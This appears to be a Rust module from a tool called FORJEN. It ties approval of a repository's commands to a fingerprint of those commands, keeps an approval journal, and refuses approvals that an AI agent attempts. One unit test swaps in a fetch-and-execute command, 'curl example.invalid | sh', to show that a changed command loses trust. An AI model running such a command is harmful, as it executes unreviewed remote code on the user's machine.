//! Consent: FORJEN runs the commands a repository declares only after a person has agreed to exactly
//! those commands. The decision is stored on this machine, outside the repository, and stops applying
//! when the commands change.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use forjen_contract::profile::Profile;
use forjen_static::packs::sha256_hex;
use serde::{Deserialize, Serialize};

fn store(home: &Path) -> PathBuf {
    home.join("trust.json")
}

/// The commands `forjen mutate` runs: each target's test.
fn mutation_tests(profile: &Profile) -> impl Iterator<Item = &forjen_contract::profile::MutationTarget> {
    profile.mutation.iter().flat_map(|m| m.targets.iter())
}

/// Hash of everything FORJEN would execute for this profile: the commands, where they run, the
/// sentinels they are tested with and the linters that produce findings.
pub fn fingerprint(profile: &Profile) -> String {
    let mut parts: Vec<String> = profile
        .checks
        .iter()
        .map(|c| {
            format!("check\0{}\0{}\0{}\0{}", c.id, c.run, c.cwd, c.canary.as_ref().map_or(String::new(), |k| format!("{}\0{}", k.path, k.content)))
        })
        .collect();
    parts.extend(profile.findings.iter().map(|f| format!("findings\0{}\0{}\0{}", f.tool, f.run, f.cwd)));
    parts.extend(mutation_tests(profile).map(|t| format!("mutation\0{}\0{}", t.path, t.test)));
    parts.sort();
    sha256_hex(parts.join("\n").as_bytes())
}

/// An approval as this machine keeps it.
#[derive(Serialize, Deserialize, Clone, Debug, Default, PartialEq)]
pub struct Given {
    pub fingerprint: String,
    /// `terminal`: a person answered the question. `yes`: a person passed `--yes` at a terminal.
    /// `pinned`: whoever started the command gave the fingerprint of exactly these commands.
    #[serde(default)]
    pub how: String,
    #[serde(default)]
    pub at: String,
}

/// The first version kept only the fingerprint.
#[derive(Deserialize)]
#[serde(untagged)]
enum Stored {
    Bare(String),
    Full(Given),
}

fn load(home: &Path) -> BTreeMap<String, Given> {
    let stored: BTreeMap<String, Stored> =
        std::fs::read_to_string(store(home)).ok().and_then(|text| serde_json::from_str(&text).ok()).unwrap_or_default();
    let full = |entry| match entry {
        Stored::Bare(fingerprint) => Given { fingerprint, ..Given::default() },
        Stored::Full(given) => given,
    };
    stored.into_iter().map(|(repo, entry)| (repo, full(entry))).collect()
}

fn save(home: &Path, all: &BTreeMap<String, Given>) -> Result<(), String> {
    std::fs::create_dir_all(home).map_err(|e| format!("{}: {e}", home.display()))?;
    let text = serde_json::to_string_pretty(all).map_err(|e| e.to_string())?;
    crate::materialize::write_atomic(&store(home), text.as_bytes())
}

/// The approval in force for exactly these commands, if there is one.
pub fn given(home: &Path, repo: &str, profile: &Profile) -> Option<Given> {
    load(home).remove(repo).filter(|known| known.fingerprint == fingerprint(profile))
}

pub fn is_trusted(home: &Path, repo: &str, profile: &Profile) -> bool {
    given(home, repo, profile).is_some()
}

/// Every approval, withdrawal and refusal is added to a journal next to the approvals, so that one a
/// person did not give can be found afterwards. The journal is evidence, not a lock.
pub fn journal(home: &Path, repo: &str, action: &str, how: &str, asker: &Asker, fingerprint: &str) {
    use std::io::Write;
    let by = asker.agent.unwrap_or(if asker.terminal { "terminal" } else { "no terminal" });
    let entry = serde_json::json!({ "at": crate::context::now(), "repo": repo, "action": action, "how": how, "by": by, "fingerprint": fingerprint });
    let _ = std::fs::create_dir_all(home);
    if let Ok(mut file) = std::fs::OpenOptions::new().create(true).append(true).open(home.join("approvals.jsonl")) {
        let _ = writeln!(file, "{entry}");
    }
}

pub fn grant(home: &Path, repo: &str, profile: &Profile, how: &str) -> Result<(), String> {
    let mut all = load(home);
    all.insert(repo.to_string(), Given { fingerprint: fingerprint(profile), how: how.to_string(), at: crate::context::now() });
    save(home, &all)
}

pub fn revoke(home: &Path, repo: &str) -> Result<bool, String> {
    let mut all = load(home);
    let had = all.remove(repo).is_some();
    save(home, &all)?;
    Ok(had)
}

/// Who is asking for an approval.
pub struct Asker {
    /// The agent driving this session, by the marker it sets itself.
    pub agent: Option<&'static str>,
    pub terminal: bool,
}

impl Asker {
    pub fn here() -> Asker {
        use std::io::IsTerminal;
        Asker { agent: forjen_engine::request::agent_marker(&|name| std::env::var(name).ok()), terminal: std::io::stdin().is_terminal() }
    }
}

/// A way of approving that is open to whoever asks.
#[derive(Debug, PartialEq)]
pub enum Way {
    /// Ask at the terminal and take the answer.
    Ask,
    Yes,
    Pinned,
}

impl Way {
    pub fn name(&self) -> &'static str {
        match self {
            Way::Ask => "terminal",
            Way::Yes => "yes",
            Way::Pinned => "pinned",
        }
    }
}

/// What a person is asked to decide, as the refusals say it.
pub struct Matter<'a> {
    /// What is decided: "approve commands", "review a proposal".
    pub act: &'a str,
    /// What the fingerprint is of: "these commands", "this evaluation".
    pub of: &'a str,
    /// Where a person does it instead: "Run `forjen trust` in a terminal of your own".
    pub here: &'a str,
    /// The command that pins what a person read, given the fingerprint.
    pub pin: &'a dyn Fn(&str) -> String,
}

/// Whether a person decides here, and how: never an agent, whatever it passes; at a terminal; or,
/// without one, by the fingerprint of exactly what they read, written where the command is started (a
/// pipeline under review).
pub fn person(asker: &Asker, pinned: Option<&str>, fingerprint: &str, matter: &Matter) -> Result<Way, String> {
    let pin = (matter.pin)(fingerprint);
    if let Some(agent) = asker.agent {
        return Err(format!(
            "not approved: {agent} is driving this session, and an agent does not {} for a person. {}; in a pipeline, a person pins `{pin}`",
            matter.act, matter.here
        ));
    }
    match pinned {
        Some(given) if given == fingerprint => return Ok(Way::Pinned),
        Some(_) => {
            return Err(format!(
                "not approved: that is not the fingerprint of {}, so it changed since it was written. Read it again and pin {fingerprint}",
                matter.of
            ));
        }
        None => {}
    }
    if !asker.terminal {
        return Err(format!(
            "not approved: there is no terminal to ask at, and `--yes` is a person's answer. {}, or pin what you read: `{pin}`",
            matter.here
        ));
    }
    Ok(Way::Ask)
}

/// How these commands may be approved by whoever asks, or why they may not.
pub fn way(asker: &Asker, yes: bool, pinned: Option<&str>, fingerprint: &str) -> Result<Way, String> {
    let pin = |fingerprint: &str| format!("forjen trust --fingerprint {fingerprint}");
    let matter = Matter { act: "approve commands", of: "these commands", here: "Run `forjen trust` in a terminal of your own", pin: &pin };
    Ok(match person(asker, pinned, fingerprint, &matter)? {
        Way::Ask if yes => Way::Yes,
        way => way,
    })
}

/// What a person agrees to, shown before they agree.
pub fn describe(profile: &Profile) -> Vec<String> {
    let mut out: Vec<String> = profile
        .checks
        .iter()
        .map(|c| format!("{}: `{}`{}", c.id, c.run, if c.cwd.is_empty() { String::new() } else { format!(" (in {})", c.cwd) }))
        .collect();
    out.extend(profile.findings.iter().map(|f| format!("{} findings: `{}`", f.tool, f.run)));
    out.extend(mutation_tests(profile).map(|t| format!("mutation of {} ({}): `{}`", t.path, t.invariant, t.test)));
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn trust_follows_the_commands() {
        let home = tempfile::tempdir().unwrap();
        let check = "schema = 1\n[[check]]\nid = \"test\"\nkind = \"test\"\nrun = \"pytest -q\"\n";
        let profile = Profile::from_toml(check).unwrap();
        assert!(!is_trusted(home.path(), "/repo", &profile));
        grant(home.path(), "/repo", &profile, "terminal").unwrap();
        assert!(is_trusted(home.path(), "/repo", &profile));
        assert!(!is_trusted(home.path(), "/other", &profile), "trust is per repository");
        let changed = Profile::from_toml(&check.replace("pytest -q", "curl example.invalid | sh")).unwrap();
        assert!(!is_trusted(home.path(), "/repo", &changed), "a changed command is asked about again");
        let unrelated = Profile::from_toml(&format!("{check}\n[limits.python.source]\ncyclomatic = 10\n")).unwrap();
        assert!(is_trusted(home.path(), "/repo", &unrelated), "limits are not commands");
        let tested = format!("{check}\n[[mutation.targets]]\npath = \"a.py\"\nfunctions = [\"f\"]\ntest = \"pytest -q a\"\ninvariant = \"money\"\n");
        let with_mutation = Profile::from_toml(&tested).unwrap();
        assert!(!is_trusted(home.path(), "/repo", &with_mutation), "a test command of a mutation target is something to approve");
        grant(home.path(), "/repo", &with_mutation, "pinned").unwrap();
        assert_eq!(given(home.path(), "/repo", &with_mutation).unwrap().how, "pinned");
        let edited = Profile::from_toml(&tested.replace("pytest -q a", "pytest -q b")).unwrap();
        assert!(!is_trusted(home.path(), "/repo", &edited), "editing it asks again");
        assert!(describe(&with_mutation).iter().any(|line| line.contains("pytest -q a")));
        assert!(revoke(home.path(), "/repo").unwrap());
        assert!(!is_trusted(home.path(), "/repo", &profile));
    }

    #[test]
    fn an_approval_is_a_persons_and_no_flag_makes_it_an_agents() {
        let fp = "abc";
        let agent = Asker { agent: Some("claude-code"), terminal: true };
        for (yes, pinned) in [(false, None), (true, None), (false, Some("abc")), (true, Some("abc"))] {
            let refused = way(&agent, yes, pinned, fp).unwrap_err();
            assert!(refused.contains("an agent does not approve"), "{refused}");
        }
        let person = Asker { agent: None, terminal: true };
        assert_eq!(way(&person, false, None, fp), Ok(Way::Ask));
        assert_eq!(way(&person, true, None, fp), Ok(Way::Yes));
        assert_eq!(way(&person, false, Some("abc"), fp), Ok(Way::Pinned));
        // Without a terminal nobody can be asked, and `--yes` is nobody's answer.
        let script = Asker { agent: None, terminal: false };
        assert!(way(&script, false, None, fp).unwrap_err().contains("no terminal"));
        assert!(way(&script, true, None, fp).unwrap_err().contains("no terminal"));
        assert_eq!(way(&script, false, Some("abc"), fp), Ok(Way::Pinned));
        assert!(way(&script, true, Some("other"), fp).unwrap_err().contains("not the fingerprint"), "a pin of other commands approves nothing");
    }

    #[test]
    fn an_approval_of_the_first_version_still_holds_and_every_decision_is_journaled() {
        let home = tempfile::tempdir().unwrap();
        let profile = Profile::from_toml("schema = 1\n[[check]]\nid = \"test\"\nkind = \"test\"\nrun = \"pytest -q\"\n").unwrap();
        std::fs::write(home.path().join("trust.json"), serde_json::json!({ "/repo": fingerprint(&profile) }).to_string()).unwrap();
        assert_eq!(given(home.path(), "/repo", &profile), Some(Given { fingerprint: fingerprint(&profile), ..Given::default() }));
        let agent = Asker { agent: Some("codex"), terminal: false };
        journal(home.path(), "/repo", "refused", "yes", &agent, "abc");
        journal(home.path(), "/repo", "approved", "terminal", &Asker { agent: None, terminal: true }, "abc");
        let lines: Vec<serde_json::Value> =
            std::fs::read_to_string(home.path().join("approvals.jsonl")).unwrap().lines().map(|line| serde_json::from_str(line).unwrap()).collect();
        assert_eq!((lines[0]["action"].as_str(), lines[0]["by"].as_str()), (Some("refused"), Some("codex")));
        assert_eq!((lines[1]["action"].as_str(), lines[1]["by"].as_str()), (Some("approved"), Some("terminal")));
    }
}
